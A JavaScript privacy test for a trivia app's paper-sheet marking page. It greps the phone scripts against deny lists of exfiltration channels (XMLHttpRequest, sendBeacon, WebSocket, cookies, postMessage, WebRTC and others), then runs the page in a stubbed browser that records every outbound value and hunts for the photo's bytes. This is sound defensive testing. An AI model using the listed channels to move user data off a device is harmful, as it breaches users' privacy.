/* THE PHOTO OF A PAPER SHEET NEVER LEAVES THE PHONE, RUN, not only read (privacy review 18 Nov 2026, FIX FIRST 1).

   The draft privacy wording says the photo of a team's answer sheet is read on the host's phone and is not sent to venueplay
   or to anyone else. Until now that rested on one grep by the builder. This proves it two ways:

   1. A look at the files the marking phone runs (trivia/mark.html and the two scripts that see the picture, vp-sheetread.js and
      vp-papersheet.js; vp-paperphoto.js, the bar computer's half, too): no XMLHttpRequest, sendBeacon, FormData, WebSocket,
      EventSource, toBlob, toDataURL, IndexedDB or Cache API anywhere; mark.html makes ONE network call, a JSON POST, loads only
      its five known scripts, and keeps only the marking pass on the phone.
   2. A RUN of the real mark.html script under jsc, in a stand-in browser that records every network call and every storage
      write. It is fed a drawn photo of a real sheet (tools/paper-sheet-sim.js) down BOTH ways in: the live camera (readImage,
      what the camera loop calls) and "Take a photo instead" (a picked file, through the page's own file handler). The host
      adds a new team by typing its name and confirms the sheet. Every body sent is then checked: JSON with only the allowed
      keys for its address (picks, sheet code or number, team name, round, game, session), small, no data: URL, no base64, no
      run of pixel numbers, not the file's name. Nothing else (XHR, beacon, socket, FormData) was ever touched, and the
      picked file's object URL was let go.

   Added 18 Nov (main's review and review 1 of the tests): the other doors out of a page. The stand-in browser now also
   records every Image or element src/href (other than the picked file's own blob: URL), HTML with a src in it, a style
   url(), document.cookie, postMessage, window.open, a page move, form submit, a Worker, navigator.share and clipboard,
   IndexedDB, the Cache API, a service worker and any Supabase storage, table, function or channel call; toDataURL and
   toBlob sit on the canvas element as in a browser, so using them is seen in the run. Every value handed to anything
   (the calls, storage, the address bar, each door above) is searched for the drawn photo's own bytes (as a list, as
   base64, inside a data: URL); two controls prove the recorders and the photo finder see what they look for. The run
   ends with a synchronous throw when any check failed (drainMicrotasks first), so jsc exits non-zero (3) on a failure.

   Added 28 Nov (queue/photo-marking-v2, the tests5 review's five SHOULD FIXes, before the photo goes ON): every catch in mark.html,
   vp-sheetread.js and vp-papersheet.js, every timer, queued microtask and promise failure handler is watched, and any error it swallows
   fails the run (a browser part the stand-in lacks, such as Notification, CSS.paintWorklet, PaymentRequest, FontFace, CSSStyleSheet or
   BroadcastChannel, used to throw quietly inside the page's own try/catch); window is the global seen through a recorder, so a name read
   off it that the stand-in lacks fails too (also when the page only tests for it); localStorage.k = v is a storage write like setItem;
   a timer given text is a door; image-set() in a style is a door like url(); canvas.toDataURL gives the canvas's own picture; the timer,
   microtask and end-of-run controls count the photo's finds exactly, so a page leak landing inside a control's window is no longer
   hidden by it; and the phone's storage is checked again at the very end.

   The Worker half (no route keeps an image it is sent) is tools/test-paper-photo-worker-no-image.js.

   Run: jsc tools/test-paper-photo-no-upload.js   (from the repo root) */
/* window is the global seen through a recorder (28 Nov, tests5 review SHOULD 3): any name the page reads off window that the stand-in
   browser does not have (Notification, PaymentRequest, CSS, BroadcastChannel, FontFace, CSSStyleSheet ...) is noted, because in a real
   browser it is there and may send the picture out. */
var GLOBAL = this, UNKNOWN = [];
var WIN = new Proxy(GLOBAL, { get: function (o, k) { if (typeof k === 'string' && !(k in o)) UNKNOWN.push(k); return o[k]; } });
var window = WIN, self = WIN;
var ran = 0, bad = 0;
function show(n, c, extra) { ran++; print((c ? '  ok   ' : '  FAIL ') + n + (extra && !c ? '   -> ' + extra : '')); if (!c) bad++; }

var MARK = 'venueplay/app/trivia/mark.html';
var PHONE_FILES = [MARK, 'venueplay/app/vp-sheetread.js', 'venueplay/app/vp-papersheet.js', 'venueplay/app/vp-paperphoto.js'];
/* vp-paperphoto.js is the bar computer's half (it loads scripts and opens the print window on purpose), so the extra doors
   below are banned in the three files the marking phone runs with the picture in memory. vp-session.js is loaded by mark.html
   for the host sign-in only; it is checked never to touch the page's picture at all. */
var PHONE_PICTURE_FILES = [MARK, 'venueplay/app/vp-sheetread.js', 'venueplay/app/vp-papersheet.js'];

print('\n1. the files the marking phone runs');
var BANNED = [['XMLHttpRequest', /XMLHttpRequest/], ['sendBeacon', /sendBeacon/], ['FormData', /FormData/], ['WebSocket', /WebSocket/],
  ['EventSource', /EventSource/], ['toBlob', /toBlob\s*\(/], ['toDataURL', /toDataURL\s*\(/], ['IndexedDB', /indexedDB/i],
  ['the Cache API', /\bcaches\s*\./], ['navigator.share', /navigator\.share/], ['a Blob', /new\s+Blob\s*\(/], ['FileReader', /FileReader/]];
PHONE_FILES.forEach(function (f) {
  var src = readFile(f), hits = BANNED.filter(function (b) { return b[1].test(src); }).map(function (b) { return b[0]; });
  show(f + ': no ' + BANNED.map(function (b) { return b[0]; }).join(', '), hits.length === 0, hits.join(', '));
});
['venueplay/app/vp-sheetread.js', 'venueplay/app/vp-papersheet.js', 'venueplay/app/vp-paperphoto.js'].forEach(function (f) {
  show(f + ': no fetch at all', !/\bfetch\s*\(/.test(readFile(f)));
});
var DOORS = [['import()', /\bimport\s*\(/], ['location.href, assign or replace', /location\s*\.\s*(href\s*=[^=]|assign|replace)/], ['window.open', /window\s*\.\s*open\s*\(/],
  ['postMessage', /postMessage/], ['document.cookie', /cookie/], ['Supabase storage or an upload', /storage\s*\.\s*from\s*\(|\.upload\s*\(/], ['a service worker', /serviceWorker/],
  ['OffscreenCanvas', /OffscreenCanvas|convertToBlob/], ['createImageBitmap', /createImageBitmap/], ['btoa', /\bbtoa\s*\(/],
  ['a script, img, iframe, link, form, a, object or embed element', /createElement\s*\(\s*["'](script|img|iframe|link|form|a|object|embed|audio|video|source)["']/i],
  ['a src, href or action set by setAttribute', /setAttribute\s*\(\s*["'](src|href|action|formaction|srcset|poster|ping)["']/i], ['a form submit', /\.(request)?[sS]ubmit\s*\(/],
  ['a Worker', /\bnew\s+(Shared)?Worker\s*\(|importScripts/], ['the clipboard', /clipboard/], ['srcdoc or srcset', /srcdoc|srcset/], ['a .href set', /\.href\s*=[^=]/], ['document.write', /document\s*\.\s*write/],
  ['WebRTC or WebTransport', /RTCPeerConnection|RTCDataChannel|createDataChannel|WebTransport/], ['new Audio(url)', /\bnew\s+Audio\s*\(/], ['outerHTML', /outerHTML/],
  ['a bare location assignment', /\blocation\s*=[^=]/],
  ['a location part set', /\blocation\s*\.\s*(search|pathname|hash|host|hostname|port|protocol)\s*=[^=]/]];
PHONE_PICTURE_FILES.forEach(function (f) {
  var src = readFile(f), hits = DOORS.filter(function (b) { return b[1].test(src); }).map(function (b) { return b[0]; });
  show(f + ': no other door out (' + DOORS.map(function (b) { return b[0]; }).join(', ') + ')', hits.length === 0, hits.join(', '));
});
var markSrc = readFile(MARK);
var fetches = markSrc.match(/\bfetch\s*\(/g) || [];
show('mark.html: exactly one network call, and it posts JSON.stringify(body)', fetches.length === 1 &&
  markSrc.indexOf('return fetch(API + path, { method: "POST", headers: h, body: JSON.stringify(body) })') >= 0, fetches.length + ' fetch call(s)');
var srcs = (markSrc.match(/<script[^>]*\ssrc="[^"]*"/g) || []).map(function (s) { return /src="([^"]*)"/.exec(s)[1]; });
var WANT_SRCS = ['/app/vendor/supabase-js-2.118.0.min.js', '/app/vp-session.js', '/app/vendor/jsQR-1.4.0.min.js', '/app/vp-papersheet.js', '/app/vp-sheetread.js'];
show('mark.html loads only its five known scripts (nothing new that could send a picture)', srcs.join('|') === WANT_SRCS.join('|'), srcs.join(', '));
var sets = markSrc.match(/\.setItem\(/g) || [];
var imgs = markSrc.match(/new\s+Image\s*\(/g) || [], srcSets = markSrc.match(/\.src\s*=[^=]/g) || [];
show('mark.html makes one Image and sets one src, the picked file\'s own blob URL (no Image or src beacon)', imgs.length === 1 && srcSets.length === 1 &&
  markSrc.indexOf('var img = new Image(), url = URL.createObjectURL(f);') >= 0 && markSrc.indexOf('    img.src = url;\n') >= 0, imgs.length + ' new Image, ' + srcSets.length + ' .src =');
var sessSrc = readFile('venueplay/app/vp-session.js');
show('vp-session.js (loaded by mark.html for the host sign-in) never touches the page\'s picture: no VPMark, ImageData, canvas or toDataURL', !/VPMark|ImageData|canvas|toDataURL|toBlob/.test(sessSrc));
show('mark.html writes the phone\'s storage in one place only (the marking pass)', sets.length === 1 && /\(stay \? localStorage : sessionStorage\)\.setItem\(KEY, JSON\.stringify\(o\)\)/.test(markSrc), sets.length + ' setItem');

/* ---- 2. the real page script, run in a stand-in browser ---- */
print('\n2. the real mark.html script, fed a photo both ways in');
/* errors the page swallows (28 Nov, tests5 review SHOULD 3): a browser part the stand-in lacks throws a ReferenceError or TypeError,
   and a try/catch in the page would hide it, and with it whatever that part would have sent. Every catch in mark.html, vp-sheetread.js
   and vp-papersheet.js, every timer and every promise failure handler is watched, and any error it swallows fails the run. */
var SWALLOWED = [];
function __swallow(e, where) { SWALLOWED.push(where + ': ' + (e && e.name ? e.name + ': ' + e.message : String(e))); }
function watchCatches(src, where) {
  var all = (src.match(/\bcatch\b/g) || []).length - (src.match(/\.catch\s*\(/g) || []).length, n = 0;
  src = src.replace(/\bcatch\s*\(\s*([A-Za-z_$][\w$]*)\s*\)\s*\{/g, function (m, v) { n++; return 'catch (' + v + ') { __swallow(' + v + ', ' + JSON.stringify(where) + ');'; })
           .replace(/\bcatch\s*\{/g, function () { n++; return 'catch (__e) { __swallow(__e, ' + JSON.stringify(where) + ');'; });
  WATCHED.push({ where: where, all: all, watched: n });
  return src;
}
var WATCHED = [];
(function () { var then = Promise.prototype.then;
  Promise.prototype.then = function (ok, no) { return then.call(this, ok, typeof no === 'function' ? function (r) { __swallow(r, 'a promise failure handler'); return no.apply(this, arguments); } : no); }; })();
function loadWatched(f) { (0, eval)(watchCatches(readFile(f), f)); }
load('venueplay/app/vendor/jsQR-1.4.0.min.js');
(function () { var jscLoad = load;   // paper-sheet-sim.js loads vp-papersheet.js: that one goes through the watch too
  load = function (f) { return /vp-papersheet\.js$/.test(f) ? loadWatched(f) : jscLoad(f); };
  jscLoad('tools/paper-sheet-sim.js'); load = jscLoad; })();
window = WIN; self = WIN;   // paper-sheet-sim.js sets window back to the bare global
loadWatched('venueplay/app/vp-sheetread.js');

var SID = '33333333-3333-4333-8333-333333333333', GAME = '77777777-7777-4777-8777-777777777777';
var CASE = SIM.makeCase('clean', 0, { design: 3, mark: 'fill' });
// the drawn photo as a phone's canvas hands it over: RGBA bytes, 0..255 (the sim draws one grey channel)
var PHOTO = (function (g) { var d = new Uint8ClampedArray(g.w * g.h * 4); for (var i = 0; i < g.w * g.h; i++) { d[4 * i] = d[4 * i + 1] = d[4 * i + 2] = g.gray[i]; d[4 * i + 3] = 255; } return { w: g.w, h: g.h, data: d }; })(CASE.img);
var FILE_NAME = 'IMG_4471-sheet-photo.jpg';
var FINISHED = false;
/* the photo's own fingerprint: a stretch of it with real detail in it (not blank paper), as the bytes a page could send */
function b64(a) { var T = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/', s = '';
  for (var i = 0; i < a.length; i += 3) { var n = (a[i] << 16) | ((a[i + 1] || 0) << 8) | (a[i + 2] || 0);
    s += T[(n >> 18) & 63] + T[(n >> 12) & 63] + (i + 1 < a.length ? T[(n >> 6) & 63] : '=') + (i + 2 < a.length ? T[n & 63] : '='); } return s; }
var FP = (function () {
  for (var at = 0; at + 400 < PHOTO.data.length; at += 4 * 97) {
    var d = {}, n = 0; for (var i = at; i < at + 96; i++) if (!d[PHOTO.data[i]]) { d[PHOTO.data[i]] = 1; n++; }
    if (n >= 8) break;
  }
  var bytes = Array.prototype.slice.call(PHOTO.data, at, at + 300), keys = [bytes.slice(0, 24).join(','), bytes.slice(1, 25).join(','), bytes.slice(2, 26).join(',')];
  for (var k = 0; k < 3; k++) keys.push(b64(bytes.slice(k, k + 90)).slice(8, 40));   // base64 at each of the three byte alignments
  var obj = []; for (var j = at; j < at + 12; j++) obj.push('"' + j + '":' + PHOTO.data[j]); keys.push(obj.join(','));
  return { at: at, keys: keys };
})();
/* where the photo is in a list of texts: its own bytes or base64 (also URL-escaped), a data: URL, a long base64 run, a long run
   of numbers, a typed array written out as an object, or anything over 2000 characters (except a whole HTML write: the marking list is legitimately long, and all its other rules still apply) */
function photoIn(list) {
  var why = [];
  list.forEach(function (t) {
    t = String(t); var u = t; try { u = decodeURIComponent(t); } catch (e) {}
    [t, u].forEach(function (s, w) {
      FP.keys.forEach(function (k, i) { if (s.indexOf(k) >= 0) why.push('the photo\'s own bytes (' + (i < 3 ? 'a list' : i < 6 ? 'base64' : 'an object') + ') in ' + t.slice(0, 50)); });
      if (/data:/i.test(s)) why.push('a data: URL in ' + t.slice(0, 50));
      if (/[A-Za-z0-9+\/]{120,}/.test(s)) why.push('base64 in ' + t.slice(0, 50));
      if (/(\d{1,3}\s*,\s*){64,}/.test(s)) why.push('a run of pixel numbers in ' + t.slice(0, 50));
      if (/("\d+"\s*:\s*\d{1,3}\s*,\s*){32,}/.test(s)) why.push('a typed array written out in ' + t.slice(0, 50));
    });
    if (t.length > 2000 && t.indexOf('html: ') !== 0) why.push(t.length + ' characters in ' + t.slice(0, 50));
  });
  return why;
}

// what the stand-in browser saw
var NET = [], OTHER = [], STORE = {}, URLS = { made: [], freed: [] }, TIMERS = [];
function note(what) { OTHER.push(what); }
/* every other door out of a page: OUT holds what went through one (any use is a failure); VALS holds every value the page handed
   to anything (calls, storage, address bar, doors), searched afterwards for the photo itself */
var OUT = [], VALS = [], PAGEURLS = [];
function asText(v) { try { return typeof v === 'string' ? v : (JSON.stringify(v) || String(v)); } catch (e) { return String(v); } }
function out(how, v) { OUT.push(how); VALS.push(how + ': ' + asText(v)); }
function made(u) { return URLS.made.some(function (m) { return m.url === u; }); }
function Worker(u) { out('a Worker', u); this.postMessage = function (m) { out('Worker.postMessage', m); }; }
var SharedWorker = Worker;
function OffscreenCanvas() { out('OffscreenCanvas', ''); }
function createImageBitmap(x) { out('createImageBitmap', x); return Promise.resolve({}); }
function postMessage(m) { out('postMessage', m); }
var parent = window, top = window, opener = null;
function open(u) { out('window.open', u); return null; }
var indexedDB = { open: function (n) { out('IndexedDB', n); return {}; } };
var caches = { open: function (n) { out('the Cache API', n); return Promise.resolve({ put: function (k, v) { out('Cache.put', k); } }); } };
function XMLHttpRequest() { note('XMLHttpRequest'); this.open = function () {}; this.send = function () { note('XMLHttpRequest.send'); }; this.setRequestHeader = function () {}; }
function WebSocket() { note('WebSocket'); this.send = function () { note('WebSocket.send'); }; }
function EventSource() { note('EventSource'); }
function FormData() { note('FormData'); this.append = function () {}; }
function Blob() { note('Blob'); }
function FileReader() { note('FileReader'); this.readAsDataURL = function () {}; }
function ImageData(data, w, h) { this.data = data; this.width = w; this.height = h; }
function URLSearchParams(s) { var m = {}; String(s || '').replace(/^\?/, '').split('&').forEach(function (p) { if (!p) return; var i = p.indexOf('='); m[decodeURIComponent(i < 0 ? p : p.slice(0, i))] = i < 0 ? '' : decodeURIComponent(p.slice(i + 1)); }); this.get = function (k) { return k in m ? m[k] : null; }; }
var URL = { createObjectURL: function (f) { var u = 'blob:https://venueplay.com.au/' + URLS.made.length; URLS.made.push({ url: u, file: f }); return u; },
  revokeObjectURL: function (u) { URLS.freed.push(u); } };
/* timers, intervals and animation frames really run (added 18 Nov, review 3 of the tests): each is queued against a virtual clock and
   runTimers() runs the due ones in order, a bounded window at a time, so a leak the page schedules for later is seen like any other */
var CLOCK = 0, TSEQ = 0, TFIRED = 0;
function timerAdd(f, ms, every, args) { if (typeof f !== 'function') { if (f != null) out('a timer given text to run', f); return 0; }   // a browser runs the text (tests5 review SHOULD 5)
  TIMERS.push({ id: ++TSEQ, f: f, at: CLOCK + Math.max(0, +ms || 0), every: every ? Math.max(1, +ms || 0) : 0, args: args }); return TSEQ; }
function timerDel(id) { TIMERS = TIMERS.filter(function (t) { return t.id !== id; }); }
function setTimeout(f, ms) { return timerAdd(f, ms, false, Array.prototype.slice.call(arguments, 2)); }
function setInterval(f, ms) { return timerAdd(f, ms, true, Array.prototype.slice.call(arguments, 2)); }
function clearTimeout(id) { timerDel(id); }
function clearInterval(id) { timerDel(id); }
function requestAnimationFrame(f) { return timerAdd(function () { f(CLOCK); }, 16, false, []); }
function cancelAnimationFrame(id) { timerDel(id); }
/* queueMicrotask, requestIdleCallback and MessageChannel (added 18 Nov, review 4 of the tests): a leak scheduled through them is run and
   recorded like any other (before, the page hit a ReferenceError that its own try/catch swallowed). A message to a port is not a door in
   itself (it stays inside the page); what the receiver does with it is recorded by the other recorders. */
function queueMicrotask(f) { if (typeof f !== 'function') return; Promise.resolve().then(function () { try { f(); } catch (e) { __swallow(e, 'a queued microtask'); } }); }
function requestIdleCallback(f) { return timerAdd(function () { f({ didTimeout: false, timeRemaining: function () { return 50; } }); }, 1, false, []); }
function cancelIdleCallback(id) { timerDel(id); }
function MessagePort() { this.onmessage = null; this.__l = []; this.__other = null; }
MessagePort.prototype.addEventListener = function (t, f) { if (t === 'message') this.__l.push(f); };
MessagePort.prototype.removeEventListener = function (t, f) { this.__l = this.__l.filter(function (x) { return x !== f; }); };
MessagePort.prototype.start = MessagePort.prototype.close = function () {};
MessagePort.prototype.postMessage = function (m) { var to = this.__other; if (!to) return;
  timerAdd(function () { var ev = { data: m, target: to }; if (typeof to.onmessage === 'function') to.onmessage(ev); to.__l.slice().forEach(function (f) { f.call(to, ev); }); }, 0, false, []); };
function MessageChannel() { this.port1 = new MessagePort(); this.port2 = new MessagePort(); this.port1.__other = this.port2; this.port2.__other = this.port1; }
function runTimers(windowMs, maxFires) {
  var end = CLOCK + windowMs, fired = 0;
  for (;;) {
    var due = TIMERS.filter(function (t) { return t.at <= end; }).sort(function (a, b) { return a.at - b.at || a.id - b.id; })[0];
    if (!due || fired >= maxFires) break;
    CLOCK = Math.max(CLOCK, due.at); fired++; TFIRED++;
    if (due.every) due.at = CLOCK + due.every; else timerDel(due.id);
    try { due.f.apply(null, due.args); } catch (e) { __swallow(e, 'a timer'); }
    return true;   // one at a time: the caller lets the promises settle between timers
  }
  CLOCK = Math.max(CLOCK, end); return false;
}
var LOCV = { search: '?s=' + SID + '&h=ONEUSECODE', pathname: '/app/trivia/mark.html', hash: '', host: 'venueplay.com.au', hostname: 'venueplay.com.au', port: '', protocol: 'https:' };
var LOC = new Proxy({
  assign: function (u) { out('a page move', u); }, replace: function (u) { out('a page move', u); }, reload: function () {} },
  /* and any part of location the stand-in has no accessor for (origin, username, password, a made-up name) is a page move when set too */
  { set: function (o, k, v) { if (Object.prototype.hasOwnProperty.call(o, k)) o[k] = v; else out('a page move', v); return true; } });
/* every part of location is an accessor: reading gives the value, setting any of them is a page move (added 18 Nov, review 3 of the tests) */
['search', 'pathname', 'hash', 'host', 'hostname', 'port', 'protocol'].forEach(function (k) {
  Object.defineProperty(LOC, k, { enumerable: true, get: function () { return LOCV[k]; }, set: function (u) { out('a page move', u); } });
});
/* location is an accessor on the global (not a var), so window.location = url and a bare location = url are recorded as a page move */
Object.defineProperty(window, 'location', { configurable: true, get: function () { return LOC; }, set: function (u) { out('a page move', u); } });
Object.defineProperty(LOC, 'href', { get: function () { return 'https://venueplay.com.au' + this.pathname + this.search; }, set: function (u) { out('a page move', u); } });
/* WebRTC, WebTransport and Audio: each can carry bytes or a GET out of the phone, so any use is a failure (added 18 Nov, review 2 of the tests) */
function RTCDataChannel(label) { out('RTCPeerConnection.createDataChannel', label); this.send = function (m) { out('RTCDataChannel.send', m); }; }
function RTCPeerConnection(cfg) { out('RTCPeerConnection', cfg); this.createDataChannel = function (l) { return new RTCDataChannel(l); }; }
function WebTransport(u) { out('WebTransport', u); }
function Audio(u) { if (u !== undefined) out('new Audio', u); this.play = function () { return Promise.resolve(); }; }
Object.defineProperty(Audio.prototype, 'src', { get: function () { return this.__s || ''; }, set: function (u) { this.__s = u; out('Audio.src', u); } });
var history = { replaceState: function (s, t, u) { PAGEURLS.push(String(u)); VALS.push('address bar: ' + asText(u) + asText(s)); }, pushState: function (s, t, u) { out('history.pushState', String(u) + asText(s)); } };
function storage(name) { var api = { getItem: function (k) { return (name + k) in STORE ? STORE[name + k] : null; }, setItem: function (k, v) { STORE[name + k] = String(v); VALS.push(name + k + ': ' + String(v)); }, removeItem: function (k) { delete STORE[name + k]; } };
  /* localStorage.k = v and localStorage['k'] = v write the phone's storage too (tests5 review SHOULD 2): recorded like setItem */
  return new Proxy(api, { set: function (o, k, v) { k = String(k); STORE[name + k] = String(v); VALS.push(name + k + ': ' + String(v)); return true; },
    get: function (o, k) { if (k in o) return o[k]; k = String(k); return (name + k) in STORE ? STORE[name + k] : undefined; } }); }
var localStorage = storage('local:'), sessionStorage = storage('session:');
var navigator = { userAgent: 'jsc', sendBeacon: function (u, d) { note('sendBeacon'); VALS.push('beacon: ' + asText(u) + asText(d)); return true; }, mediaDevices: undefined,
  share: function (d) { out('navigator.share', d); return Promise.resolve(); }, clipboard: { writeText: function (t) { out('the clipboard', t); return Promise.resolve(); }, write: function (t) { out('the clipboard', t); return Promise.resolve(); } },
  serviceWorker: { register: function (u) { out('a service worker', u); return Promise.resolve({}); } } };

/* A canvas: drawing a picture onto it and reading it back gives that picture's pixels, so "Take a photo instead" reads the
   drawn sheet the way a phone would. */
function Ctx(cv) { this.cv = cv; }
Ctx.prototype.drawImage = function (src) { if (src && src.__px) this.cv.__px = src.__px; else if (src && src.__fromCanvas) this.cv.__px = src.__fromCanvas; };
Ctx.prototype.getImageData = function (x, y, w, h) { var p = this.cv.__px || { w: w, h: h, data: new Uint8ClampedArray(w * h * 4) }; return { width: p.w, height: p.h, data: p.data }; };
Ctx.prototype.putImageData = function (d) { this.cv.__fromCanvas = { w: d.width, h: d.height, data: d.data }; };
['clearRect', 'fillRect', 'save', 'restore', 'translate', 'rotate', 'beginPath', 'moveTo', 'lineTo', 'closePath', 'stroke'].forEach(function (k) { Ctx.prototype[k] = function () {}; });
Ctx.prototype.toDataURL = function () { note('toDataURL'); return 'data:image/png;base64,AAAA'; };   // not where a browser has it; kept in case
function El(tag, id) {
  this.tagName = String(tag || 'div').toUpperCase(); this.id = id || ''; this.innerHTML = ''; this.value = ''; this.disabled = false; this.hidden = false;
  this.checked = false; this.style = {}; this.children = []; this.h = {}; this.attrs = {}; this.clientWidth = 360; this.clientHeight = 640; this.width = 0; this.height = 0;
  var cls = {}; this.classList = { toggle: function (c, on) { if (on === undefined) on = !cls[c]; cls[c] = !!on; }, contains: function (c) { return !!cls[c]; }, add: function (c) { cls[c] = true; }, remove: function (c) { cls[c] = false; } };
}
/* text written into an element is searched for the photo, and a style element's text (or a rule inserted into its sheet) with url() or @import is a door
   (added 18 Nov, review 4 of the tests); a script element's text is searched too */
function textWrite(el, v) { v = String(v); if (v === '') return;
  if (el.tagName === 'STYLE') htmlWrite(v); else VALS.push('text: ' + v); }
['textContent', 'innerText'].forEach(function (k) {
  Object.defineProperty(El.prototype, k, { get: function () { return this.__t || ''; }, set: function (v) { this.__t = String(v); textWrite(this, v); } });
});
Object.defineProperty(El.prototype, 'sheet', { get: function () { var me = this;
  function rule(r) { r = String(r); VALS.push('css rule: ' + r); if (/url\s*\(|image-set\s*\(|@import/i.test(r)) out('a style rule with url()', r); return 0; }
  return me.__sheet || (me.__sheet = { cssRules: [], insertRule: rule, addRule: function (sel, r) { return rule(sel + '{' + r + '}'); }, replaceSync: rule, replace: function (r) { rule(r); return Promise.resolve(); } }); } });
El.prototype.addEventListener = function (t, f) { (this.h[t] = this.h[t] || []).push(f); };
El.prototype.fire = function (t, ev) { var self = this; (this.h[t] || []).forEach(function (f) { f.call(self, ev || { target: self }); }); };
El.prototype.click = function () { this.fire('click'); };
El.prototype.appendChild = function (c) { this.children.push(c); if (c && c.__text !== undefined) textWrite(this, c.__text); return c; };
El.prototype.setAttribute = function (k, v) { this.attrs[k] = String(v); if (/^(src|href|action|formaction|srcdoc|srcset|poster|data|ping|style)$/i.test(k) && (k.toLowerCase() !== 'style' || CSSFETCH.test(String(v))) && !made(String(v))) out(this.tagName.toLowerCase() + ' ' + k, v); };
El.prototype.getAttribute = function (k) { return k in this.attrs ? this.attrs[k] : null; };
El.prototype.closest = function () { return this; };
El.prototype.getContext = function () { return this.__ctx || (this.__ctx = new Ctx(this)); };
// toDataURL and toBlob live on the canvas ELEMENT in a browser, so that is where the stand-in has them (review 1, 18 Nov)
El.prototype.toDataURL = function () { note('toDataURL'); var p = this.__px || this.__fromCanvas;   // the canvas's own picture, as a browser gives it (28 Nov)
  return 'data:image/png;base64,' + (p ? b64(Array.prototype.slice.call(p.data, 0, Math.min(p.data.length, FP.at + 400))) : 'AAAA'); };
El.prototype.toBlob = function (cb) { note('toBlob'); if (cb) Promise.resolve().then(function () { cb({}); }); };
El.prototype.submit = El.prototype.requestSubmit = function () { out('a form submit', this.attrs); };
/* every HTML string the page writes goes into VALS whole (so the photo finder searches all of it, not only src/href), and any attribute or
   rule that can fetch an address is a door in itself: meta refresh, @import, background=, formaction, xlink:href, content with url= */
var HTMLDOOR = /\b(src|href|srcset|action|formaction|poster|data|ping|background|http-equiv|xlink:href)\s*=|\burl\s*=|url\s*\(|image-set\s*\(|@import/i;
var CSSFETCH = /url\s*\(|image-set\s*\(/i;   // image-set() and -webkit-image-set() fetch an address like url() (tests5 review SHOULD 4)
function htmlWrite(v) { v = String(v); if (v !== '') VALS.push('html: ' + v); if (HTMLDOOR.test(v)) out('HTML with a src', v); }
El.prototype.insertAdjacentHTML = function (w, h) { htmlWrite(h); };
Object.defineProperty(El.prototype, 'outerHTML', { get: function () { return this.__ohtml || ''; }, set: function (v) {
  this.__ohtml = String(v); htmlWrite(v); } });
['src', 'href', 'action', 'srcdoc', 'srcset', 'poster', 'data', 'ping', 'formAction'].forEach(function (k) {
  Object.defineProperty(El.prototype, k, { get: function () { return (this.__u && this.__u[k]) || ''; }, set: function (v) {
    (this.__u = this.__u || {})[k] = v; if (!made(v)) out(this.tagName.toLowerCase() + '.' + k, v); } });
});
Object.defineProperty(El.prototype, 'innerHTML', { get: function () { return this.__html || ''; }, set: function (v) {
  this.__html = String(v); htmlWrite(v); } });
Object.defineProperty(El.prototype, 'style', { get: function () {
  if (!this.__style) this.__style = new Proxy({ setProperty: function (k, v) { VALS.push('style: ' + String(v)); if (CSSFETCH.test(String(v))) out('a style url()', v); } }, { set: function (o, k, v) { o[k] = v; VALS.push('style: ' + String(v)); if (CSSFETCH.test(String(v))) out('a style url()', v); return true; } });
  return this.__style; }, set: function () {} });
El.prototype.play = function () { return Promise.resolve(); };
var ELS = {};
var document = {
  getElementById: function (id) { return ELS[id] || (ELS[id] = new El('div', id)); },
  createElement: function (t) { return new El(t); },
  createTextNode: function (t) { return { nodeType: 3, __text: String(t), textContent: String(t) }; },
  querySelectorAll: function () { return []; },
  head: new El('head'), body: new El('body'),
  write: function (h) { out('document.write', h); }, writeln: function (h) { out('document.write', h); }
};
Object.defineProperty(document, 'location', { get: function () { return LOC; }, set: function (u) { out('a page move', u); } });
Object.defineProperty(document, 'cookie', { get: function () { return ''; }, set: function (v) { out('document.cookie', v); } });
/* A picked file: the browser opens it as a picture, then the page draws it on a canvas. */
function Image() { this.naturalWidth = 0; this.naturalHeight = 0; }
Object.defineProperty(Image.prototype, 'src', { set: function (u) {
  var it = URLS.made.filter(function (m) { return m.url === u; })[0], me = this;
  if (!it) out('Image.src', u);   // an Image pointed anywhere but the picked file's own blob: URL is a GET that leaves the phone
  if (!it || !it.file.__px) { Promise.resolve().then(function () { me.onerror && me.onerror(); }); return; }
  me.__px = it.file.__px; me.naturalWidth = it.file.__px.w; me.naturalHeight = it.file.__px.h;
  Promise.resolve().then(function () { me.onload && me.onload(); });
} });
function sbDoor(what) { return function (a) { out('Supabase ' + what, a); var me = { upload: function (p, d) { out('Supabase storage upload', [p, d]); return Promise.resolve({}); },
  insert: function (r) { out('Supabase insert', r); return Promise.resolve({}); }, upsert: function (r) { out('Supabase upsert', r); return Promise.resolve({}); },
  update: function (r) { out('Supabase update', r); return Promise.resolve({}); }, send: function (m) { out('Supabase channel send', m); return Promise.resolve({}); },
  subscribe: function () { return me; }, on: function () { return me; }, select: function () { return Promise.resolve({ data: [] }); } }; return me; }; }
var supabase = { createClient: function () { return { auth: { getSession: function () { return Promise.resolve({ data: { session: null } }); } },
  storage: { from: sbDoor('storage') }, from: sbDoor('table'), rpc: sbDoor('rpc'), channel: sbDoor('channel'), functions: { invoke: sbDoor('function') } }; } };

/* The Worker, as far as the phone is concerned: answers by address, and records exactly what it was sent. */
var markCalls = 0;
function reply(o, status) { return Promise.resolve({ status: status || 200, json: function () { return Promise.resolve(JSON.parse(JSON.stringify(o))); } }); }
function fetch(url, opts) {
  opts = opts || {};
  NET.push({ url: String(url), method: opts.method || 'GET', headers: opts.headers || {}, body: opts.body, bodyType: typeof opts.body });
  VALS.push('fetch ' + String(url) + ' ' + asText(opts.headers) + ' ' + asText(opts.body));
  var path = String(url).replace(/^https:\/\/game\.venueplay\.com\.au/, '');
  if (path === '/paper/phone') return reply({ token: 'phone-pass', exp: 4102444800, venue: 'The Mini Bar', host: 'Sam' });
  if (path === '/host/paper/now') return reply({ state: 'photos', round: 1, rounds: 4, game_id: GAME, 'in': 0, of: 1, teams: [] });
  if (path === '/host/paper/team') return reply({ state: 'added', team: '7', name: 'Nan\'s Army' });
  if (path === '/host/paper/mark') {
    var b = JSON.parse(opts.body); markCalls++;
    if (markCalls === 1) return reply({ state: 'needs_team', no: 7, layout: 'A', teams: [] });
    if (!b.commit) { var res = []; for (var q = 1; q <= 10; q++) res.push({ q: q, correct_index: q % 4 }); return reply({ state: 'read', team: '7', name: 'Nan\'s Army', no: 7, results: res }); }
    return reply({ state: 'saved', team: '7', 'in': 1, of: 2 });
  }
  return reply({ error: 'unexpected' }, 404);
}

// the page's own script: the last <script> with no src
var inline = markSrc.match(/<script>([\s\S]*?)<\/script>/g);
